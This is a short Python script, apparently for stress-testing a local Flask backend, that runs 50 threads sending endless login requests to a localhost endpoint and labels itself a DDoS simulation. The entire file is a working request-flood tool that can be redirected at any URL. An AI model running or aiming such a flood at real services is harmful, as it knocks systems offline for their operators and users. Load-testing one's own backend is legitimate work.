import requests
import threading
import time
import sys

# Target API (Unified Flask Backend)
TARGET_URL = "http://localhost:5000/api/login"
THREAD_COUNT = 50  
TOTAL_REQUESTS = 0

def flood():
    global TOTAL_REQUESTS
    while True:
        try:
            # Simulate a login attempt to exhaust backend resources
            payload = {"username": "flood_test", "password": "password123"}
            response = requests.post(TARGET_URL, json=payload, timeout=1)
            TOTAL_REQUESTS += 1
            if TOTAL_REQUESTS % 100 == 0:
                print(f"[+] Multi-threaded Flood: {TOTAL_REQUESTS} requests sent...")
        except requests.exceptions.RequestException:
            print("[-] Server unreachable or timing out...")
            time.sleep(1)

if __name__ == "__main__":
    print(f"🚀 Initializing High-Volume DDoS Simulation...")
    print(f"🎯 Target: {TARGET_URL}")
    print(f"🧵 Threads: {THREAD_COUNT}")
    print("-" * 40)
    
    threads = []
    for i in range(THREAD_COUNT):
        t = threading.Thread(target=flood)
        t.daemon = True
        threads.append(t)
        t.start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Attack halted by user.")
        sys.exit()
